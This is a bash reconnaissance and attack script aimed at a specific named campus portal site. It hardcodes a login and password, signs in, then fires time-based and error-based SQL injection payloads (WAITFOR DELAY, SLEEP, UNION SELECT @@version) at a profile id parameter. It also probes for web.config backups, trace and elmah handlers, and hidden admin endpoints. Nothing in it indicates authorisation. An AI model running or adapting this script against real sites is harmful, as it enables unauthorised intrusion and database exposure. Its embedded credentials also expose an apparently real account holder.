#!/bin/bash

BASE_URL="https://portal.cloudcampus24.com"
USERNAME="DHA570292@dcc"
PASSWORD="Byazid129"
COOKIE_FILE="auth_cookies.txt"
OUTPUT_FILE="version_fingerprinting_results.txt"

echo "========================================" | tee "$OUTPUT_FILE"
echo "Advanced Version Fingerprinting" | tee -a "$OUTPUT_FILE"
echo "Target: $BASE_URL" | tee -a "$OUTPUT_FILE"
echo "Date: $(date)" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Login first
echo -e "\n[+] Logging in..." | tee -a "$OUTPUT_FILE"
LOGIN_RESPONSE=$(curl -s -c "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login")
CSRF_TOKEN=$(echo "$LOGIN_RESPONSE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

curl -s -b "$COOKIE_FILE" -c "$COOKIE_FILE" \
  -X POST "${BASE_URL}/UserAuth/Login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${CSRF_TOKEN}" \
  > /dev/null

echo "[+] Authenticated" | tee -a "$OUTPUT_FILE"

# ============================================
# 1. DETAILED HTTP HEADER ANALYSIS
# ============================================
echo -e "\n[1] HTTP Headers Analysis" | tee -a "$OUTPUT_FILE"
echo "=========================" | tee -a "$OUTPUT_FILE"

curl -s -I "$BASE_URL" | tee -a "$OUTPUT_FILE"

# Check for specific headers
echo -e "\n[+] Checking for version disclosure headers..." | tee -a "$OUTPUT_FILE"
HEADERS=$(curl -s -I "$BASE_URL")

echo "$HEADERS" | grep -i "Server:" | tee -a "$OUTPUT_FILE"
echo "$HEADERS" | grep -i "X-Powered-By:" | tee -a "$OUTPUT_FILE"
echo "$HEADERS" | grep -i "X-AspNet-Version:" | tee -a "$OUTPUT_FILE"
echo "$HEADERS" | grep -i "X-AspNetMvc-Version:" | tee -a "$OUTPUT_FILE"
echo "$HEADERS" | grep -i "X-SourceFiles:" | tee -a "$OUTPUT_FILE"

# ============================================
# 2. ASP.NET VERSION FINGERPRINTING
# ============================================
echo -e "\n[2] ASP.NET Version Fingerprinting" | tee -a "$OUTPUT_FILE"
echo "===================================" | tee -a "$OUTPUT_FILE"

# Try to access ViewState
echo "[+] Checking ViewState for version info..." | tee -a "$OUTPUT_FILE"
curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc" | grep -o '__VIEWSTATE.*value="[^"]*"' | head -c 200 | tee -a "$OUTPUT_FILE"

# Check for ASP.NET version via error messages
echo -e "\n[+] Testing for ASP.NET version via errors..." | tee -a "$OUTPUT_FILE"
curl -s "${BASE_URL}/nonexistent.aspx" | grep -oP "Version \d+\.\d+\.\d+" | tee -a "$OUTPUT_FILE"

# Check ScriptResource handler
echo -e "\n[+] Checking ScriptResource handler..." | tee -a "$OUTPUT_FILE"
curl -s "${BASE_URL}/ScriptResource.axd" | head -20 | tee -a "$OUTPUT_FILE"

# ============================================
# 3. SQL SERVER VERSION DETECTION
# ============================================
echo -e "\n[3] SQL Server Version Detection" | tee -a "$OUTPUT_FILE"
echo "=================================" | tee -a "$OUTPUT_FILE"

# Time-based SQL injection to detect version
echo "[+] Testing SQL Server version via time-based injection..." | tee -a "$OUTPUT_FILE"

sql_version_payloads=(
    "' WAITFOR DELAY '0:0:5';--"  # SQL Server specific
    "' OR SLEEP(5)--"  # MySQL specific
    "' OR pg_sleep(5)--"  # PostgreSQL specific
    "'; WAITFOR DELAY '00:00:05'--"
)

for payload in "${sql_version_payloads[@]}"; do
    echo "[*] Testing payload: $payload" | tee -a "$OUTPUT_FILE"
    START_TIME=$(date +%s)

    RESPONSE=$(curl -s -b "$COOKIE_FILE" -w "\n%{time_total}" \
        "${BASE_URL}/UserProfile/ProfileFull?id=${payload}" 2>&1)

    END_TIME=$(date +%s)
    TIME_DIFF=$((END_TIME - START_TIME))

    echo "Response time: ${TIME_DIFF}s" | tee -a "$OUTPUT_FILE"
    if [ $TIME_DIFF -ge 5 ]; then
        echo "[!] DELAY DETECTED - SQL Server likely present!" | tee -a "$OUTPUT_FILE"
    fi
done

# Error-based version detection
echo -e "\n[+] Testing for SQL Server error messages..." | tee -a "$OUTPUT_FILE"
error_payloads=(
    "' AND 1=CONVERT(int,@@version)--"
    "' UNION SELECT @@version,NULL,NULL,NULL,NULL--"
    "'; SELECT @@version--"
)

for payload in "${error_payloads[@]}"; do
    echo "[*] Testing: $payload" | tee -a "$OUTPUT_FILE"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${payload}")

    # Look for SQL Server version strings
    echo "$RESPONSE" | grep -oP "Microsoft SQL Server \d+|SQL Server \d{4}" | tee -a "$OUTPUT_FILE"
    echo "$RESPONSE" | grep -i "version" | grep -i "sql" | head -3 | tee -a "$OUTPUT_FILE"
done

# ============================================
# 4. JAVASCRIPT FILE ANALYSIS
# ============================================
echo -e "\n[4] JavaScript File Analysis for Version Info" | tee -a "$OUTPUT_FILE"
echo "==============================================" | tee -a "$OUTPUT_FILE"

# Common JS files that might contain version info
js_files=(
    "/Scripts/jquery-3.4.1.js"
    "/Scripts/jquery-3.3.1.js"
    "/Scripts/jquery-2.2.4.js"
    "/Scripts/jquery-1.12.4.js"
    "/Scripts/bootstrap.js"
    "/Scripts/modernizr-2.8.3.js"
    "/bundles/jquery"
    "/bundles/bootstrap"
)

for js_file in "${js_files[@]}"; do
    echo "[*] Checking: $js_file" | tee -a "$OUTPUT_FILE"
    RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}${js_file}")
    if [ "$RESPONSE" = "200" ]; then
        echo "[+] Found: $js_file (Status: $RESPONSE)" | tee -a "$OUTPUT_FILE"
        curl -s "${BASE_URL}${js_file}" | head -10 | grep -i "version\|jquery\|bootstrap" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 5. .NET FRAMEWORK VERSION DETECTION
# ============================================
echo -e "\n[5] .NET Framework Version Detection" | tee -a "$OUTPUT_FILE"
echo "=====================================" | tee -a "$OUTPUT_FILE"

# Check for specific .NET version indicators
dotnet_paths=(
    "/trace.axd"
    "/elmah.axd"
    "/glimpse.axd"
)

for path in "${dotnet_paths[@]}"; do
    echo "[*] Checking: $path" | tee -a "$OUTPUT_FILE"
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}${path}")
    echo "Status: $STATUS" | tee -a "$OUTPUT_FILE"
    if [ "$STATUS" != "404" ]; then
        curl -s "${BASE_URL}${path}" | grep -oP "Version \d+\.\d+\.\d+\.\d+" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 6. IIS VERSION FINGERPRINTING
# ============================================
echo -e "\n[6] IIS Version Detailed Fingerprinting" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Check for IIS-specific files
iis_files=(
    "/web.config"
    "/Web.config"
    "/web.config.bak"
    "/Web.config.old"
    "/iisstart.htm"
    "/welcome.png"
)

for file in "${iis_files[@]}"; do
    echo "[*] Checking: $file" | tee -a "$OUTPUT_FILE"
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}${file}")
    echo "Status: $STATUS" | tee -a "$OUTPUT_FILE"
    if [ "$STATUS" = "200" ]; then
        echo "[!] FOUND: $file" | tee -a "$OUTPUT_FILE"
        curl -s "${BASE_URL}${file}" | head -50 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 7. DATABASE VERSION VIA AUTHENTICATED ENDPOINTS
# ============================================
echo -e "\n[7] Database Version via Authenticated Endpoints" | tee -a "$OUTPUT_FILE"
echo "=================================================" | tee -a "$OUTPUT_FILE"

# Check if any debug/admin endpoints leak version info
admin_endpoints=(
    "/Admin/System"
    "/Admin/Info"
    "/Admin/About"
    "/System/Info"
    "/System/Version"
    "/api/version"
    "/api/system"
    "/Debug"
    "/Trace"
)

for endpoint in "${admin_endpoints[@]}"; do
    echo "[*] Checking: $endpoint" | tee -a "$OUTPUT_FILE"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" -b "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    echo "Status: $STATUS" | tee -a "$OUTPUT_FILE"

    if [ "$STATUS" = "200" ]; then
        echo "[+] Accessible!" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | grep -i "version\|database\|sql" | head -10 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 8. METADATA FILES
# ============================================
echo -e "\n[8] Checking for Metadata and Config Files" | tee -a "$OUTPUT_FILE"
echo "===========================================" | tee -a "$OUTPUT_FILE"

metadata_files=(
    "/robots.txt"
    "/sitemap.xml"
    "/.well-known/security.txt"
    "/humans.txt"
    "/version.txt"
    "/VERSION"
    "/CHANGELOG"
    "/CHANGELOG.md"
    "/package.json"
)

for file in "${metadata_files[@]}"; do
    echo "[*] Checking: $file" | tee -a "$OUTPUT_FILE"
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}${file}")
    if [ "$STATUS" = "200" ]; then
        echo "[+] Found: $file" | tee -a "$OUTPUT_FILE"
        curl -s "${BASE_URL}${file}" | head -30 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 9. ASSEMBLY VERSION INFORMATION
# ============================================
echo -e "\n[9] .NET Assembly Version Information" | tee -a "$OUTPUT_FILE"
echo "======================================" | tee -a "$OUTPUT_FILE"

# Try to trigger .NET errors that might reveal assembly versions
error_endpoints=(
    "/Account/InvalidAction"
    "/Admin/Test"
    "/api/test"
)

for endpoint in "${error_endpoints[@]}"; do
    echo "[*] Testing: $endpoint" | tee -a "$OUTPUT_FILE"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    echo "$RESPONSE" | grep -oP "Version=\d+\.\d+\.\d+\.\d+" | tee -a "$OUTPUT_FILE"
    echo "$RESPONSE" | grep -i "PublicKeyToken" | tee -a "$OUTPUT_FILE"
done

echo -e "\n========================================" | tee -a "$OUTPUT_FILE"
echo "Version Fingerprinting Complete" | tee -a "$OUTPUT_FILE"
echo "Results saved to: $OUTPUT_FILE" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"
